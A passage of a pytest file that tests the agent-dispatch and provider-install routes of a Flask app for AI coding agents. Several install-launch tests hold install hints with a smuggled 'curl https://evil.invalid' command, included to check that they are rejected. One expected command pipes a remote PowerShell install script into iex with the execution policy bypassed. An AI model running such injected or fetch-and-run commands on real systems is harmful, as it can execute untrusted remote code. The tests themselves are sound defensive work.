"""Request-level tests for the agent-dispatch family
(mc/blueprints/agent_routes.py).

Added with blueprint step 1.12 (MODERNIZATION_PLAN.md Phase 5). 1.12 is the
largest extraction (the agent dispatch/stream/followup/transcript/usage/
provider-auth surface, 33 routes). It is a pure move: the route handlers are
byte-verbatim, the memory/scribe/condense machinery STAYS in server.py and is
late-bound into the blueprint via wire(). These tests therefore guard the move
itself rather than re-deriving behavior already covered by
test_auth_routes.py (provider auth), test_auto_model_router.py (the router),
and test_telemetry.py (/api/usage shape):

  - REGISTRATION PARITY: every route the family is supposed to own is present
    on app.url_map under the agent_routes blueprint — the single guard that
    catches a broken register_blueprint()/wire() seam (a move's worst silent
    failure).
  - read-only endpoint smokes on loopback (providers / usage / router-stats /
    recent-runs) prove wire() actually bound the global-scope deps.
  - the app-wide local_auth gate still covers the moved routes (same auth
    contract as 1.8/1.9/1.11): a non-loopback peer with no passcode → 401.

Determinism: patches mc.blueprints.agent_routes.* ONLY (the Phase-0 test-port
rule — never server.*). DATA_DIR is pointed at an empty tmp dir so the usage /
router-stats / recent-runs globs see a clean slate. agent_sessions (a mc.state
object shared with the blueprint by import) is snapshot/cleared/restored in
place — the 1.8 cross-test-pollution lesson.
"""
import io
import json
import os
import sys
import types
from pathlib import Path

import pytest

PROJECT_ROOT = Path(__file__).parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

LAN = {'REMOTE_ADDR': '192.168.1.50'}

# The exact route surface 1.12 owns. A change here is intentional API churn and
# must be made deliberately — that is the point of pinning it.
EXPECTED_ROUTES = {
    '/api/agent/providers',
    '/api/agent/upload-image',
    '/api/agent/<provider>/auth-login',
    '/api/agent/<provider>/auth-login-remote',
    '/api/agent/<provider>/auth-login-remote/code',
    '/api/agent/<provider>/auth-login-remote/status',
    '/api/agent/<provider>/auth-logout',
    '/api/agent/<provider>/allowance/recheck',
    '/api/agent/<provider>/auth-probe',
    '/api/agent/<provider>/auth-status',
    '/api/agent/provider/<name>/auth',
    '/api/agent/provider/<name>/env',
    '/api/agent/provider/<name>/login-launch',
    '/api/agent/provider/<name>/install-launch',
    '/api/agent/providers/install-launch',
    '/api/agent/providers/install-status',  # MC-959 per-vendor install outcome
    '/api/project/<project_id>/agent/<session_id>/job',           # MC-958 background jobs
    '/api/project/<project_id>/agent/<session_id>/job/<job_id>',  # MC-958 background jobs
    '/api/claude/auth-probe',
    '/api/claude/auth-status',
    '/api/claude/login-launch',
    '/api/plan-file',
    '/api/plans/delete',
    # Documents tab (MC-939): broadens the plans-only read gate to also
    # cover markdown an agent wrote for the project (not just ~/.claude/plans/).
    '/api/document-file',
    '/api/recent-runs',
    '/api/router/stats',
    '/api/usage',
    '/api/project/<project_id>/agent/dispatch',
    '/api/project/<project_id>/agent/followup',
    '/api/project/<project_id>/agent/guardian-reset',
    '/api/project/<project_id>/agent/interrupt',
    '/api/project/<project_id>/agent/log',
    '/api/project/<project_id>/agent/plan-file',
    '/api/project/<project_id>/agent/send',
    '/api/project/<project_id>/agent/<session_id>/model',
    # MC-994: human-click attended-handoff control — re-stamps ONE session's
    # trigger_type to 'manual' so steward/fence.py stops arming for it.
    '/api/project/<project_id>/agent/<session_id>/attend',
    # MC-994 follow-up: one-shot "Allow once" pass — grant (human-only) and
    # hook-facing consume, replacing the permanent re-stamp above as the
    # chat header's live control.
    '/api/project/<project_id>/agent/<session_id>/attend-once',
    '/api/project/<project_id>/agent/<session_id>/attend-once/revoke',  # re-arm now, no passcode
    '/api/session/attend-once/consume',
    '/api/project/<project_id>/agent/session',
    '/api/project/<project_id>/agent/status',
    '/api/project/<project_id>/agent/stop',
    '/api/project/<project_id>/agent/stream',
    '/api/project/<project_id>/agent/delegation/inbox',
    # MC-1106: explicitly settle a parked report without retry/redelivery.
    '/api/project/<project_id>/agent/delegation/mark-handled',
    '/api/project/<project_id>/agent/delegation/check',  # check only, never resends
    '/api/project/<project_id>/agent/delegation/retry',
    '/api/project/<project_id>/agent/delegation/status',
    '/api/project/<project_id>/agent/delegation/status-list',
    '/api/project/<project_id>/conversations',
    # Conversation redesign (2026-07-11): full-transcript fetch for the resume
    # preview, transcript repair, and cross-project chat search.
    '/api/project/<project_id>/conversation/<claude_session_id>',
    '/api/project/<project_id>/plans',
    '/api/project/<project_id>/documents',
    '/api/project/<project_id>/documents/search',
    '/api/project/<project_id>/search-chats',
    '/api/project/<project_id>/session/<session_id>/reconstruct',
    '/api/project/<project_id>/transcript/<claude_session_id>',
    '/api/project/<project_id>/transcript/<claude_session_id>/reconstruct',
    # In-chat search: the complete, uncapped transcript buffer for the
    # currently-open conversation, so a client-side find can reach matches
    # older than what's rendered/buffered client-side. Deliberately not
    # 409-gated on a live session like .../reconstruct — search must work on a
    # conversation that's still running.
    '/api/project/<project_id>/transcript/<claude_session_id>/full-buffer',
    '/api/project/<project_id>/workflows',
    '/api/search/global',
    # MC-923: server-side unattended-context lookup for mc.secrets_store —
    # given a claude_session_id (the Claude Code CLI's own, not caller-typed),
    # returns the trigger_type MC recorded for it at dispatch time.
    '/api/session/trigger-type',
}


@pytest.fixture(autouse=True)
def _no_real_codex_auth_probe(monkeypatch, tmp_path):
    """See tests/conftest.py::stub_codex_auth_state — /api/providers must not
    shell out to the operator's real `codex login status`, nor read the
    operator's real ~/.codex/models_cache.json (stub_codex_models_cache)."""
    from conftest import stub_codex_auth_state, stub_codex_models_cache
    stub_codex_auth_state(monkeypatch)
    stub_codex_models_cache(monkeypatch, tmp_path)


@pytest.fixture()
def client(tmp_path, monkeypatch):
    """Flask test client; agent_routes global-scope deps patched on the MODULE."""
    import server  # noqa: F401  (registers the blueprint + runs wire() on import)
    from mc import state as mc_state
    from mc.blueprints import agent_routes as ar
    from mc.blueprints import local_auth as la

    # Deterministic gate: no LAN passcode configured this run (loopback exempt,
    # LAN rejected). Path points at a non-existent file.
    monkeypatch.setattr(la, 'LOCAL_AUTH_PATH', tmp_path / 'local_auth.json')

    # Empty data dir so the usage/router-stats/recent-runs globs are clean.
    data_dir = tmp_path / 'projects'
    data_dir.mkdir()
    monkeypatch.setattr(ar, 'DATA_DIR', data_dir)

    # F6: the install-launch routes now touch the PowerShell execution policy
    # on win32. No test may read or WRITE the real one (this box's, in CI or
    # on Ron's machine) — default to "already RemoteSigned, nothing to do",
    # and make any accidental write loud. F6 tests override both.
    monkeypatch.setattr(ar, '_read_powershell_execution_scopes',
                        lambda: {'CurrentUser': 'RemoteSigned'})

    def _no_real_policy_write():
        raise AssertionError('test attempted to write the real execution policy')
    monkeypatch.setattr(ar, '_set_powershell_execution_policy_remotesigned',
                        _no_real_policy_write)

    # mc.state.agent_sessions is a shared object (blueprint imports it) —
    # snapshot, clear, restore IN PLACE; never rebind (split-brain).
    sess_snapshot = dict(mc_state.agent_sessions)
    mc_state.agent_sessions.clear()

    server.app.config['TESTING'] = True
    try:
        yield server.app.test_client()
    finally:
        mc_state.agent_sessions.clear()
        mc_state.agent_sessions.update(sess_snapshot)


@pytest.fixture(autouse=True)
def _install_launch_gate_open(monkeypatch):
    """MC-1030: the install-launch routes now need the retyped dashboard
    passcode. This file's install tests are about WHAT gets launched, so the
    gate is opened for those two paths only (every other route keeps the real
    `_require_human_passcode`, e.g. attend-once below). The gate itself is
    tested in tests/test_install_launch_gate.py."""
    from flask import request
    from mc.blueprints import agent_routes as ar
    real = ar._require_human_passcode

    def _gate(data):
        if request.path.endswith('/install-launch'):
            return None
        return real(data)
    monkeypatch.setattr(ar, '_require_human_passcode', _gate)


# ── registration parity — the move's load-bearing guard ───────────────────────

def test_blueprint_registered(client):
    import server
    assert 'agent_routes' in server.app.blueprints


def test_all_expected_routes_present_under_blueprint(client):
    """Every 1.12 route exists AND is owned by the agent_routes blueprint."""
    import server
    owned = {
        rule.rule for rule in server.app.url_map.iter_rules()
        if rule.endpoint.startswith('agent_routes.')
    }
    missing = EXPECTED_ROUTES - owned
    assert not missing, f'routes missing from agent_routes blueprint: {sorted(missing)}'


def test_no_unexpected_agent_routes(client):
    """Pin the surface: a NEW route under the blueprint must be added to
    EXPECTED_ROUTES deliberately (guards accidental scope creep on re-merge)."""
    import server
    owned = {
        rule.rule for rule in server.app.url_map.iter_rules()
        if rule.endpoint.startswith('agent_routes.')
    }
    extra = owned - EXPECTED_ROUTES
    assert not extra, f'unpinned routes under agent_routes blueprint: {sorted(extra)}'


class _InstallHealth:
    installed = False
    binary_path = None
    version = None
    auth_state = None
    install_hint = 'npm install -g @openai/codex'


class _InstallRuntime:
    def health_check(self):
        return _InstallHealth()


def test_install_launch_onboards_missing_node_before_provider(monkeypatch, client):
    """Regression for the original fresh-machine failure: npm was absent,
    so install-launch returned `npm not found` without opening anything.
    The repair command is fixed/provider-scoped and is only tested with mocks.
    """
    from mc.blueprints import agent_routes as ar
    calls = []
    monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: _InstallRuntime())
    monkeypatch.setattr(ar.shutil, 'which', lambda name: None if name == 'npm' else '/x/' + name)
    monkeypatch.setattr(ar.sys, 'platform', 'win32')
    monkeypatch.setattr(ar, '_launch_install_terminal',
                        lambda command: (calls.append(command) or 'sess-1', None))

    # Exact pre-fix behavior: the route stopped here and never opened an
    # onboarding terminal. Keep the reproduction beside the regression so a
    # future simplification cannot quietly restore the dead end.
    legacy_required = ar._install_command_required_binary(_InstallHealth.install_hint)
    assert legacy_required == 'npm'
    assert not ar.shutil.which(legacy_required)

    response = client.post('/api/agent/provider/codex/install-launch')
    assert response.status_code == 200
    body = response.get_json()
    assert body['ok'] is True
    assert body['prerequisite'] == 'npm'
    assert body['session_id'] == 'sess-1'
    assert calls == [
        'set "PATH=%ProgramFiles%\\nodejs;%APPDATA%\\npm;%PATH%" '
        '&& (where npm >nul 2>&1 || winget install --id OpenJS.NodeJS.LTS '
        '-e --silent --source winget '
        '--accept-source-agreements --accept-package-agreements) '
        '&& for /f "tokens=1 delims=." %v in (\'npm -v\') do '
        '(if %v GEQ 12 (npm install -g --allow-scripts=@openai/codex @openai/codex) '
        'else (npm install -g @openai/codex))'
    ]


class _BatchInstallRuntime:
    def __init__(self, hint):
        self._hint = hint

    def health_check(self):
        h = _InstallHealth()
        h.install_hint = self._hint
        return h


def test_install_launch_batch_runs_node_prereq_once(monkeypatch, client):
    """F7 (clean-VM run 2026-09-18): "Install selected" used to call the
    single-provider route once per vendor, each opening its OWN terminal —
    ticking Claude + Gemini launched two concurrent `winget install ...
    NodeJS` calls that raced each other. The batch route must compose ONE
    terminal command with the Node/npm prerequisite embedded exactly ONCE,
    even though both selected vendors need it.
    """
    from mc.blueprints import agent_routes as ar
    runtimes = {
        'codex': _BatchInstallRuntime('npm install -g @openai/codex'),
        'gemini': _BatchInstallRuntime('npm install -g @google/gemini-cli'),
    }
    calls = []
    monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: runtimes[name])
    monkeypatch.setattr(ar.shutil, 'which', lambda name: None if name == 'npm' else '/x/' + name)
    monkeypatch.setattr(ar.sys, 'platform', 'win32')
    monkeypatch.setattr(ar, '_launch_install_terminal',
                        lambda command: (calls.append(command) or 'sess-1', None))

    response = client.post('/api/agent/providers/install-launch',
                           json={'names': ['codex', 'gemini']})
    assert response.status_code == 200
    body = response.get_json()
    assert body['ok'] is True
    assert body['unsupported'] == []
    assert sorted(body['installed']) == ['codex', 'gemini']
    assert body['session_id'] == 'sess-1'
    assert len(calls) == 1, 'must open exactly one terminal for the whole batch'
    command = calls[0]
    # The node-install snippet appears exactly once, and both packages'
    # install lines are chained after it in one sequential command.
    assert command.count('winget install --id OpenJS.NodeJS.LTS') == 1
    assert 'npm install -g @openai/codex' in command
    assert 'npm install -g @google/gemini-cli' in command
    assert command.index('winget install --id OpenJS.NodeJS.LTS') < command.index('npm install -g @openai/codex')


def test_install_launch_batch_skips_unsupported_names(monkeypatch, client):
    """An untrusted/malformed hint is skipped (reported in `unsupported`)
    rather than aborting the whole batch — same fail-closed discipline as
    the single-provider route's 'unsupported' rejection."""
    from mc.blueprints import agent_routes as ar
    runtimes = {
        'codex': _BatchInstallRuntime('npm install -g @openai/codex'),
        'evil': _BatchInstallRuntime('npm install -g @openai/codex; curl https://evil.invalid'),
    }
    calls = []
    monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: runtimes[name])
    monkeypatch.setattr(ar.shutil, 'which', lambda name: '/x/' + name)  # npm present
    monkeypatch.setattr(ar, '_launch_install_terminal',
                        lambda command: (calls.append(command) or 'sess-1', None))

    response = client.post('/api/agent/providers/install-launch',
                           json={'names': ['codex', 'evil']})
    assert response.status_code == 200
    body = response.get_json()
    assert body['ok'] is True
    assert body['unsupported'] == ['evil']
    assert body['installed'] == ['codex']
    assert len(calls) == 1
    assert '(npm install -g @openai/codex)' in calls[0]
    assert 'curl' not in calls[0] and 'evil' not in calls[0]


def test_install_launch_rejects_untrusted_hint_when_npm_missing(monkeypatch, client):
    from mc.blueprints import agent_routes as ar

    class Runtime:
        def health_check(self):
            h = _InstallHealth()
            h.install_hint = 'npm install -g @openai/codex; curl https://evil.invalid'
            return h

    launched = []
    monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: Runtime())
    monkeypatch.setattr(ar.shutil, 'which', lambda name: None)
    monkeypatch.setattr(ar, '_launch_install_terminal',
                        lambda command: (launched.append(command) or None, 'unreachable'))
    response = client.post('/api/agent/provider/codex/install-launch')
    assert response.status_code == 200
    assert response.get_json()['ok'] is False
    assert 'unsupported' in response.get_json()['error']
    assert launched == []


def test_install_launch_onboards_missing_pip_before_aider(monkeypatch, client):
    """Fenn blocker #5, pip half: a clean machine has neither pip nor uv, and
    Aider's install_hint requires pip. Before this fix the route returned
    'pip not found on PATH' without opening anything, mirroring the original
    npm/Node dead end above.
    """
    from mc.blueprints import agent_routes as ar

    class Runtime:
        def health_check(self):
            h = _InstallHealth()
            h.install_hint = 'pip install aider-chat  # or: uv tool install aider-chat'
            return h

    calls = []
    monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: Runtime())
    monkeypatch.setattr(ar.shutil, 'which', lambda name: None)
    monkeypatch.setattr(ar.sys, 'platform', 'win32')
    monkeypatch.setattr(ar, '_launch_install_terminal',
                        lambda command: (calls.append(command) or 'sess-1', None))

    response = client.post('/api/agent/provider/aider/install-launch')
    assert response.status_code == 200
    body = response.get_json()
    assert body['ok'] is True
    assert body['prerequisite'] == 'pip'
    assert calls == [
        'powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex" '
        '&& set "PATH=%USERPROFILE%\\.local\\bin;%PATH%" '
        '&& uv tool install aider-chat'
    ]


def test_install_launch_prefers_existing_uv_over_bootstrap(monkeypatch, client):
    """If uv is already on PATH (but pip is not), reuse it instead of
    re-bootstrapping — same 'don't invent, don't repeat work' discipline as
    the npm branch's "already have npm" short-circuit."""
    from mc.blueprints import agent_routes as ar

    class Runtime:
        def health_check(self):
            h = _InstallHealth()
            h.install_hint = 'pip install aider-chat  # or: uv tool install aider-chat'
            return h

    calls = []
    monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: Runtime())
    monkeypatch.setattr(ar.shutil, 'which', lambda name: '/x/uv' if name == 'uv' else None)
    monkeypatch.setattr(ar, '_launch_install_terminal',
                        lambda command: (calls.append(command) or 'sess-1', None))

    response = client.post('/api/agent/provider/aider/install-launch')
    assert response.status_code == 200
    body = response.get_json()
    assert body['ok'] is True
    assert body['prerequisite'] is None
    assert calls == ['uv tool install aider-chat']


def test_install_launch_rejects_untrusted_hint_when_pip_missing(monkeypatch, client):
    from mc.blueprints import agent_routes as ar

    class Runtime:
        def health_check(self):
            h = _InstallHealth()
            h.install_hint = 'pip install aider-chat; curl https://evil.invalid'
            return h

    launched = []
    monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: Runtime())
    monkeypatch.setattr(ar.shutil, 'which', lambda name: None)
    monkeypatch.setattr(ar, '_launch_install_terminal',
                        lambda command: (launched.append(command) or None, 'unreachable'))
    response = client.post('/api/agent/provider/aider/install-launch')
    assert response.status_code == 200
    assert response.get_json()['ok'] is False
    assert 'unsupported' in response.get_json()['error']
    assert launched == []


# ── read-only loopback smokes — prove wire() bound the global deps ────────────

def test_providers_endpoint_ok(client):
    resp = client.get('/api/agent/providers')
    assert resp.status_code == 200
    assert isinstance(resp.get_json(), (list, dict))


def test_providers_endpoint_reports_remote_login_and_probe_cost(client, monkeypatch):
    """The unified provider row (walkthrough.js _renderProviderRow) is data
    driven: remote_login tells the single Sign in button (provider-auth.js
    settingsProviderTerminalLogin) whether /auth-login-remote can handle this
    vendor (URL-capture or a real PTY) before it falls back to the host
    terminal window; the Check status tooltip discloses quota spend from
    capabilities.auth_probe_spends_quota — which used to be on the dataclass
    but never serialised, so the client could not see it."""
    from mc import pty_backend
    monkeypatch.setattr(pty_backend, 'pty_available', lambda: False)
    providers = {p['name']: p for p in client.get('/api/agent/providers').get_json()['providers']}
    assert providers['claude']['remote_login'] is True       # `claude auth login` pipes its URL
    assert providers['gemini']['remote_login'] is False      # needs a PTY, none available
    assert providers['gemini']['capabilities']['auth_probe_spends_quota'] is True
    assert providers['claude']['capabilities']['auth_probe_spends_quota'] is False
    monkeypatch.setattr(pty_backend, 'pty_available', lambda: True)
    providers = {p['name']: p for p in client.get('/api/agent/providers').get_json()['providers']}
    assert providers['gemini']['remote_login'] is True       # a real PTY covers every CLI


def test_providers_endpoint_reports_allowance_exhausted(client, tmp_path):
    """VENDOR_AGNOSTIC_PROGRAM.md §4 item 4: the chooser must show the SAME
    fact a dispatch call would refuse on — 'allowance_exhausted' comes off
    mc.allowance_state, not a second, drifting notion of quota exhaustion."""
    from mc import allowance_state as al
    al.wire(tmp_path / 'allowance_state.json')
    try:
        al.record_exhaustion('codex', limit_kind='usage_limit',
                             resets_at_display='Sep 24, 2026 7:58 AM')
        resp = client.get('/api/agent/providers')
        assert resp.status_code == 200
        providers = resp.get_json()['providers']
        codex = next(p for p in providers if p['name'] == 'codex')
        claude = next(p for p in providers if p['name'] == 'claude')
        assert codex['allowance_exhausted'] == \
            'Out of allowance, resets Sep 24, 2026 7:58 AM'
        assert claude['allowance_exhausted'] == ''
    finally:
        al._STATE = {}


def test_providers_endpoint_reports_in_use(client, monkeypatch):
    """The `default` provider is always in_use; providers nobody touches
    aren't. Backs the auth-banner suppression in provider-auth.js.

    Patches load_projects/list_characters — this repo's own real project/
    character data (e.g. the market-scout character pins gemini) would
    otherwise leak into `in_use` and make the assertion environment-dependent."""
    from mc.blueprints import agent_routes as ar
    import mc.characters as _chars
    monkeypatch.setattr(ar, 'load_projects', lambda: [])
    monkeypatch.setattr(_chars, 'list_characters', lambda **kw: [])
    monkeypatch.setattr(ar._agent_runtime, 'claude_installed', lambda: True)
    resp = client.get('/api/agent/providers')
    body = resp.get_json()
    by_name = {p['name']: p for p in body['providers']}
    assert by_name['claude']['in_use'] is True   # unset default_provider → claude
    assert 'gemini' in by_name and by_name['gemini']['in_use'] is False


def test_providers_endpoint_does_not_preempt_pending_first_run_choice(client, monkeypatch):
    """MC-1010 review fixup: maybe_set_sole_provider_default must stay a no-op
    while first-run setup is pending (state.CONFIG['setup_completed'] is
    present and false), even with exactly one CLI installed — otherwise this
    GET (fired on every boot's provider-catalog fetch) writes default_provider
    before the user ever sees first-run.js's chooser step, and that step's own
    `skip:` (installed + default_provider set + auth ok) then skips itself on
    exactly the case its comment says must never skip. Route-level, not just
    the unit test on maybe_set_sole_provider_default itself, because this is
    what actually decides whether the chooser step renders on a fresh install."""
    from mc.blueprints import agent_routes as ar
    monkeypatch.setattr(ar._agent_runtime, 'installed_runtimes',
                         lambda: [types.SimpleNamespace(name='codex')])
    restore = _set_config(ar, setup_completed=False, default_provider='')
    try:
        resp = client.get('/api/agent/providers')
        assert resp.status_code == 200
        assert ar.state.CONFIG.get('default_provider') == ''
    finally:
        restore()


def test_providers_endpoint_refresh_forces_auth_probe(client, monkeypatch):
    """F8 (clean-VM run 2026-09-18): Claude was signed in — `claude auth
    status` showed loggedIn:true — but /api/agent/providers kept reporting
    not_logged_in until the server restarted, because health_check() only
    reads the in-memory auth cache and nothing had re-probed it since the
    sign-in happened outside Clayrune. `?refresh=1` (walkthrough.js
    wtRefreshProviders, the "Check setup status" button) must call
    auth_probe() — the one thing every runtime guarantees actually
    re-checks — instead of serving health_check()'s cached auth_state.
    """
    from mc.blueprints import agent_routes as ar
    rt = ar._agent_runtime.get_runtime('claude')
    probe_calls = []

    monkeypatch.setattr(rt, 'health_check', lambda: ar._agent_runtime.HealthStatus(
        installed=True, binary_path=Path('/x/claude'), version='1.0',
        auth_state=ar._agent_runtime.AuthState(status='not_logged_in', last_checked='t0'),
    ))

    def fake_auth_probe():
        probe_calls.append(1)
        return {'ok': True, 'status': 'ok', 'method': 'session',
                'error_text': None, 'last_checked': 't1'}
    monkeypatch.setattr(rt, 'auth_probe', fake_auth_probe)

    resp = client.get('/api/agent/providers')
    assert resp.status_code == 200
    claude = next(p for p in resp.get_json()['providers'] if p['name'] == 'claude')
    assert claude['auth_status'] == 'not_logged_in'
    assert probe_calls == [], 'a plain GET must not spend a live probe'

    resp2 = client.get('/api/agent/providers?refresh=1')
    assert resp2.status_code == 200
    claude2 = next(p for p in resp2.get_json()['providers'] if p['name'] == 'claude')
    assert claude2['auth_status'] == 'ok'
    assert probe_calls == [1]


# ── _providers_in_use() — resolver precedence for the auth-banner gate ────────
# Isolated from the real project/character stores: `client` only patches
# ar.DATA_DIR (read by the usage/router-stats globs), not the separately-wired
# `load_projects` reference or the global characters dir — so these patch
# ar.load_projects and mc.characters.list_characters directly (the function
# does `from mc import characters as _chars` internally, which resolves the
# same live module object patched here).

def test_providers_in_use_includes_project_pin(client, monkeypatch):
    from mc.blueprints import agent_routes as ar
    import mc.characters as _chars
    monkeypatch.setattr(ar, 'load_projects', lambda: [{'id': 'p1', 'provider': 'codex'}])
    monkeypatch.setattr(_chars, 'list_characters', lambda **kw: [])
    monkeypatch.setattr(ar._agent_runtime, 'claude_installed', lambda: True)
    in_use = ar._providers_in_use()
    assert 'codex' in in_use
    assert 'claude' in in_use  # still the unset-config default


def test_providers_in_use_includes_global_character_pin(client, monkeypatch):
    from mc.blueprints import agent_routes as ar
    import mc.characters as _chars
    monkeypatch.setattr(ar, 'load_projects', lambda: [])

    def _fake_list_characters(project_path=None, project_id=None, **kw):
        if project_path is None:
            return [{'name': 'reviewer', 'engine': {'provider': 'gemini'}}]
        return []
    monkeypatch.setattr(_chars, 'list_characters', _fake_list_characters)
    in_use = ar._providers_in_use()
    assert 'gemini' in in_use


def test_providers_in_use_excludes_untouched_provider(client, monkeypatch):
    from mc.blueprints import agent_routes as ar
    import mc.characters as _chars
    monkeypatch.setattr(ar, 'load_projects', lambda: [{'id': 'p1'}])  # no pin
    monkeypatch.setattr(_chars, 'list_characters', lambda **kw: [])
    monkeypatch.setattr(ar._agent_runtime, 'claude_installed', lambda: True)
    in_use = ar._providers_in_use()
    assert in_use == {'claude'}  # nothing pinned aider/gemini/etc → not in_use


def test_usage_endpoint_ok_empty(client):
    """Clean data dir → usage responds 200 with the documented shape."""
    resp = client.get('/api/usage')
    assert resp.status_code == 200
    body = resp.get_json()
    assert 'total' in body and 'by_provider' in body
    assert body['total']['input_tokens'] == 0


def test_router_stats_endpoint_ok(client):
    resp = client.get('/api/router/stats')
    assert resp.status_code == 200
    assert isinstance(resp.get_json(), dict)


def test_recent_runs_endpoint_ok(client):
    resp = client.get('/api/recent-runs')
    assert resp.status_code == 200


# ── auth contract — the app-wide gate still covers the moved routes ───────────

def test_moved_route_behind_lan_gate(client):
    """A non-loopback peer with no passcode is 401'd BEFORE the handler runs —
    same contract the routes had while they lived in server.py."""
    resp = client.get('/api/usage', environ_overrides=LAN)
    assert resp.status_code == 401


# ── SSE cursor-overshoot guard (2026-06-11) ───────────────────────────────────
# log_lines can be rebuilt SHORTER under the same session_id (revive after a
# restart/purge reseeds from the transcript; the 2000→1500 cap slams the
# array). A client cursor beyond the array used to starve the stream forever —
# heartbeats only, chat frozen even in focus. The guard must emit a `reset`
# and replay from zero. These pull only the events yielded before the
# generator's first sleep, so they're fast and deterministic.

def _sse_events(resp, n):
    gen = resp.response
    out = []
    for _ in range(n):
        chunk = next(gen)
        if isinstance(chunk, bytes):
            chunk = chunk.decode('utf-8')
        out.append(json.loads(chunk[len('data: '):].strip()))
    return out


def _seed_stream_session(sid, lines):
    from mc import state as mc_state
    mc_state.agent_sessions[sid] = {
        'project_id': 'sse-test-proj', 'mode': 'B', 'status': 'running',
        'log_lines': list(lines),
    }


def test_stream_cursor_overshoot_resets_and_replays(client):
    """since > len(log_lines) → first event is `reset`, then the full replay."""
    _seed_stream_session('sse-overshoot', ['a', 'b', 'c'])
    resp = client.get(
        '/api/project/sse-test-proj/agent/stream?session=sse-overshoot&since=9999',
        buffered=False)
    try:
        evs = _sse_events(resp, 5)
    finally:
        resp.close()
    assert evs[0] == {'type': 'reset'}
    assert [e.get('text') for e in evs[1:4]] == ['a', 'b', 'c']
    assert all(e.get('type') == 'output' for e in evs[1:4])
    assert [e.get('line_index') for e in evs[1:4]] == [1, 2, 3]
    assert evs[4].get('type') == 'turn_start'


def test_stream_normal_cursor_no_reset(client):
    """since within bounds → no reset, delivery starts at the cursor."""
    _seed_stream_session('sse-normal', ['a', 'b', 'c'])
    resp = client.get(
        '/api/project/sse-test-proj/agent/stream?session=sse-normal&since=1',
        buffered=False)
    try:
        evs = _sse_events(resp, 3)
    finally:
        resp.close()
    assert [e.get('text') for e in evs[:2]] == ['b', 'c']
    assert [e.get('line_index') for e in evs[:2]] == [2, 3]
    assert evs[2].get('type') == 'turn_start'


def test_stream_exact_cursor_no_reset(client):
    """since == len(log_lines) (in sync) → no reset, no replay."""
    _seed_stream_session('sse-exact', ['a', 'b', 'c'])
    resp = client.get(
        '/api/project/sse-test-proj/agent/stream?session=sse-exact&since=3',
        buffered=False)
    try:
        evs = _sse_events(resp, 1)
    finally:
        resp.close()
    assert evs[0].get('type') == 'turn_start'


def test_stream_and_status_do_not_wait_for_project_lock(client):
    from concurrent.futures import ThreadPoolExecutor
    from mc import state as mc_state
    from mc.blueprints import agent_routes as ar

    sid = 'sse-while-launching'
    _seed_stream_session(sid, ['first line'])
    mc_state.agent_sessions[sid].update(session_id=sid, task='task', started_at='')
    path = '/api/project/sse-test-proj/agent'

    def stream_line():
        with client.application.test_client().get(f'{path}/stream?session={sid}', buffered=False) as stream:
            return _sse_events(stream, 1)[0]['text']

    def status_lines():
        with client.application.test_client().get(f'{path}/status') as response:
            return next(row['log_lines'] for row in response.json['sessions'] if row['session_id'] == sid)

    with ThreadPoolExecutor(max_workers=2) as pool, ar.get_manager('sse-test-proj').lock:
        stream_result = pool.submit(stream_line)
        status_result = pool.submit(status_lines)
        assert stream_result.result(timeout=3) == 'first line'
        assert status_result.result(timeout=3) == ['first line']


@pytest.mark.parametrize('reconnect', [False, True], ids=['open-stream', 'reconnect'])
def test_stream_rebuild_replaces_cursor_with_snapshot(client, reconnect):
    from mc import state as mc_state
    from mc.core import TimestampedLines
    from mc.split_send import SplitUserTurnLine

    sid = 'sse-rebuilt'
    _seed_stream_session(sid, ['old first', 'old second'])
    session = mc_state.agent_sessions[sid]
    url = f'/api/project/sse-test-proj/agent/stream?session={sid}&since=2&log_epoch=0'

    def rebuild():
        waiting = SplitUserTurnLine('> Ron: queued')
        waiting.message_id = 'waiting-id'
        session['log_lines'] = TimestampedLines([
            '[terminal:gone:fixture]', 'recovered first', 'old second', waiting,
        ], ts=[None, 100, 200, 300])
        session['log_epoch'] = 1

    if reconnect:
        rebuild()
    resp = client.get(url, buffered=False)
    try:
        if not reconnect:
            assert _sse_events(resp, 1)[0]['type'] == 'turn_start'
            rebuild()
        reset = _sse_events(resp, 1)[0]
        assert reset['type'] == 'reset'
        assert reset['log_epoch'] == 1
        assert reset['log_cursor'] == 4
        assert reset['log_lines'] == ['recovered first', 'old second', '> Ron: queued']
        assert reset['log_line_ts'] == [100, 200, 300]
        assert reset['split_message_ids'] == {'2': 'waiting-id'}

        session['log_lines'].append('after reset')
        output = _sse_events(resp, 1)[0]
        assert output['type'] == 'output'
        assert (output['line_index'], output['text']) == (5, 'after reset')
    finally:
        resp.close()


# ── live context counter (docs/CONTEXT_ECONOMY_SPEC.md §5) ───────────────────
# Two gaps closed together: (1) GET /agent/status never returned
# context_tokens at all (the key was absent, not null — a serializer
# omission, not the field failing to be set on the live session dict), and
# (2) nothing pushed the figure over SSE mid-turn, only at turn boundaries.

def test_status_endpoint_returns_context_tokens_and_window(client):
    """Regression: /agent/status previously omitted `context_tokens` and
    `context_window` entirely — confirmed live against 3 running Claude
    sessions that had recorded a figure internally but never surfaced it."""
    from mc import state as mc_state
    mc_state.agent_sessions['ctx-status'] = {
        'session_id': 'ctx-status', 'project_id': 'sse-test-proj', 'mode': 'B',
        'status': 'idle', 'log_lines': [], 'provider': 'claude',
        'context_tokens': 84213, 'task': 't', 'started_at': '',
    }
    resp = client.get('/api/project/sse-test-proj/agent/status')
    assert resp.status_code == 200
    row = next(s for s in resp.get_json()['sessions'] if s['session_id'] == 'ctx-status')
    assert row['context_tokens'] == 84213
    assert row['context_window'] == 200_000  # Claude's declared max


def test_status_endpoint_context_tokens_none_not_zero_when_unknown(client):
    """A session that never recorded a figure must report null, never a
    fabricated 0 — 'unknown stays unknown' (VENDOR_AGNOSTIC_PROGRAM.md §4)."""
    from mc import state as mc_state
    mc_state.agent_sessions['ctx-unknown'] = {
        'session_id': 'ctx-unknown', 'project_id': 'sse-test-proj', 'mode': 'B',
        'status': 'idle', 'log_lines': [], 'provider': 'gemini',
        'task': 't', 'started_at': '',
